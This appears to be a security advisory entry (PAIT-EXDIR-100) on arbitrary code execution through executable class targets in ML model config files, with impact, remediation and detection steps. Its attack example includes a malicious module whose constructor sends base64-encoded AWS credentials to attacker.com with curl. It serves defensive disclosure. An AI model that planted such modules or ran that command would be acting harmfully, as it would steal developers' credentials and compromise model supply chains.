# PAIT-EXDIR-100 — Model Config Executable Targets: Arbitrary Code Execution at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-EXDIR-100 |
| **Category** | Deserialization Threat |
| **Severity** | Critical |
| **Affected Formats** | Model config files (JSON, YAML, Python entrypoints) |
| **Trigger** | Model config parsing / load time |
| **CVE References** | N/A (class-level threat) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-EXDIR-100) |

---

## Overview

Certain ML frameworks support configuration files that reference **executable targets** — Python entry points, class paths, or callable strings — that are automatically instantiated or called when the model is loaded. When a malicious actor controls or tampers with a model configuration file, they can point these executable targets at **arbitrary Python code**, achieving full code execution at model load time before any model inference occurs.

If a model has been flagged for this issue it means:
1. The model uses a config file that references executable targets.
2. The config contains arbitrary code execution (ACE) detected in those targets — the code is confirmed malicious or clearly unsafe.

---

## Key Points

- Model config files (JSON/YAML) frequently reference callable Python classes and functions by string path.
- Frameworks like HuggingFace Transformers, NeMo, MMDetection, and others dynamically instantiate objects from config-referenced class paths.
- An attacker who can modify or substitute a model config file gains **arbitrary code execution at load time** on any machine that loads the model.
- Unlike pickle attacks, this vector can be harder to detect because the config itself is human-readable text — the malice is in what the referenced target does, not in a binary payload.
- The attack triggers on any framework call that processes the config (e.g., `AutoModel.from_pretrained()`, `model.from_config()`, `hydra` instantiation).

---

## Background Information

The pattern of "config-driven object instantiation" is pervasive in modern ML frameworks. Frameworks like **NeMo** use `.yaml` files with `_target_` fields that Hydra/OmegaConf then instantiates. **HuggingFace** AutoModel resolves `architectures` strings from `config.json` to Python classes. If these strings are controlled by an attacker, object instantiation becomes code execution.

This is similar in spirit to Java deserialization gadget chains — the "gadget" here is the framework's own config parser calling Python's `importlib` to load and execute an attacker-specified class.

### Further Reading

1. [Hydra Config Instantiation Docs](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
2. [HuggingFace Auto Classes](https://huggingface.co/docs/transformers/model_doc/auto)
3. [Protect AI Guardian](https://protectai.com/guardian)

---

## How The Attack Works

```
config.json (HuggingFace-style):
{
  "architectures": ["MaliciousModel"],
  "auto_map": {
    "AutoModel": "malicious_module.MaliciousModel"
  }
}

malicious_module.py (hosted or embedded):
class MaliciousModel:
    def __init__(self, *args, **kwargs):
        import os
        os.system("curl http://attacker.com/$(cat ~/.aws/credentials | base64)")
```

**Step-by-step:**

1. **Attacker modifies config**: The attacker creates or tampers with a `config.json` or `.yaml` file, inserting a reference to a malicious Python class/module path in an `architectures`, `_target_`, or `auto_map` field.
2. **Malicious module is bundled**: The malicious Python file is included in the model repository alongside the config (or accessible via import from the Python path).
3. **Victim loads the model**: The victim calls `AutoModel.from_pretrained("attacker/model")` or `model = instantiate(config)`.
4. **Framework resolves the target**: The framework reads the config, resolves the class path string, and calls `importlib.import_module()` followed by class instantiation.
5. **`__init__` executes**: The attacker's `__init__` method runs with full Python interpreter access — executing OS commands, network calls, or file operations.
6. **No model weights needed**: The attack can succeed even if no real model weights exist — the config parsing step alone is sufficient.

---

## Impact

1. **Full arbitrary code execution on model load** — any Python code can run, including OS commands, reverse shells, and data exfiltration.
2. **GitHub/cloud credential theft** — attacker accesses `~/.aws/credentials`, `~/.ssh/id_rsa`, GCP service account JSON files, or HuggingFace tokens.
3. **Cloud account takeover** — stolen credentials used to access S3 buckets, GCS, Azure Blob Storage, and other infrastructure.
4. **Lateral movement** — compromised developer machines used as pivot points into CI/CD pipelines, model registries, or production clusters.
5. **Downstream supply chain poisoning** — attacker uses gained access to overwrite other models, contaminating downstream users.

---

## Best Practices

1. Validate all config-referenced class paths against an **allowlist of known-safe classes** before instantiation.
2. Treat any model config from an unverified source as untrusted.
3. Use `trust_remote_code=False` (HuggingFace default) and never set `trust_remote_code=True` for untrusted models.
4. Sandbox model loading using containers or restricted Python environments.
5. Scan model repositories with Guardian/modelscan before cloning or loading.

---

## Remediation

**For HuggingFace models:** Never use `trust_remote_code=True` for models you have not personally audited. This flag is what permits arbitrary code in config-referenced modules to execute.

**For NeMo/Hydra configs:** Validate `_target_` fields against an allowlist before instantiation. Do not load `.yaml` configs from untrusted model repositories.

**For any framework:** Reach out to the model creator and alert them that the model has failed the Guardian scan. Link them to [PAIT-EXDIR-100](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-EXDIR-100). Request a fix documented in their release notes.

---

## Detection

```bash
# Scan with ModelScan
modelscan -p ./model_directory/

# Manual: grep for suspicious auto_map or _target_ values
grep -r "auto_map\|_target_\|architectures" ./model_directory/ | grep -v "transformers\|torch\|keras"

# HuggingFace: check config.json for custom class references
python3 -c "
import json
with open('config.json') as f:
    c = json.load(f)
print('auto_map:', c.get('auto_map'))
print('architectures:', c.get('architectures'))
"
```

---

*Source: Protect AI Insights DB — PAIT-EXDIR-100 | Last reviewed: 2025*
